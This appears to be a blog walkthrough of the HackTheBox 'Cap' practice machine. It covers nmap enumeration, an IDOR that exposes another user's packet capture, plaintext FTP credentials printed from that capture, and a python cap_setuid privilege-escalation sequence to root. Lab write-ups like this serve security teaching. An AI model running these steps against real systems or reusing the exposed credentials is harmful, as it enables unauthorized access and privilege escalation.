---
title: "Hackthebox Cap Walkthrough"
description: "Hackthebox Cap Walkthrough"
date: 2026-12-17 13:11:07 +0530
categories: [Walkthrough]
tags: [hackthebox,Cap,Walkthrough,Linux]
image :
    path : /assets/img/cap/banner.png
---

- Cap is a Linux Easy Level Machine . a security dashboard lets me download packet captures by a sequential ID , so i just walk the ID back to `0` and grab someone else's capture which has FTP credentials in cleartext , then a `cap_setuid` capability on python hands me root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.4.213 --min-rate=5000 -oN cap.nmap

21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
```

- ftp , ssh and a gunicorn-hosted "Security Dashboard" on 80 . let's look at the web app .

![](/assets/img/cap/20260527222136.png)
![](/assets/img/cap/20260527222240.png)

- it's a little monitoring panel . there's a "Security Snapshot" page that captures live traffic , a network status page , and some IP config output . the snapshot page runs a capture for a few seconds and then lets me download the resulting pcap .

![](/assets/img/cap/20260527222333.png)
![](/assets/img/cap/20260527222358.png)

```
$ whatweb http://10.129.4.213/
... [200 OK] Bootstrap, HTTPServer[gunicorn], JQuery[2.2.4], Title[Security Dashboard]
```

![](/assets/img/cap/20260527222846.png)

- when i run a snapshot the URL becomes `/data/<number>` , and the download is `/data/<number>/download` . that number is my capture's id .

![](/assets/img/cap/20260527222935.png)
![](/assets/img/cap/20260527223135.png)

- the three buttons on the dashboard themselves don't do much .

![](/assets/img/cap/20260527223230.png)

- but the ID in `/data/` is the obvious lever . it's sequential and there's no access control , so i just change it to `/data/0` to pull the very first capture on the box , which was almost certainly left there by the admin .

![](/assets/img/cap/20260527223346.png)
![](/assets/img/cap/20260527224016.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i download `0.pcap` and open it in wireshark . following the FTP stream shows a login happening in plaintext .

![](/assets/img/cap/20260527231450.png)
![](/assets/img/cap/20260527231511.png)

- i almost missed it because i kept requesting `/data/1` out of habit instead of `0` .

![](/assets/img/cap/20260527232019.png)
![](/assets/img/cap/20260527232112.png)

```
user : nathan
pass : Buck3tH4TF0RM3!
```

- those creds work on FTP and on SSH . i log in over FTP first and pull the user flag .

```
$ ftp 10.129.4.213
Name: nathan
Password: Buck3tH4TF0RM3!
230 Login successful.
ftp> get user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i SSH in as nathan and check Linux capabilities with `getcap` .

![](/assets/img/cap/20260527232556.png)

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

- `cap_setuid` on the python binary is game over . i can call `os.setuid(0)` from python to become root even though i'm nathan , then spawn a shell .

```
nathan@cap:/tmp$ python3.8
>>> import os
>>> os.setuid(0)
>>> os.system('/bin/bash')
# whoami
root
# cat /root/root.txt
```

![](/assets/img/cap/20260527233139.png)
![](/assets/img/cap/20260527233216.png)

- Cap owned . a textbook IDOR to read another user's packet capture , plaintext FTP creds inside it , and a dangerous file capability for the root step .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
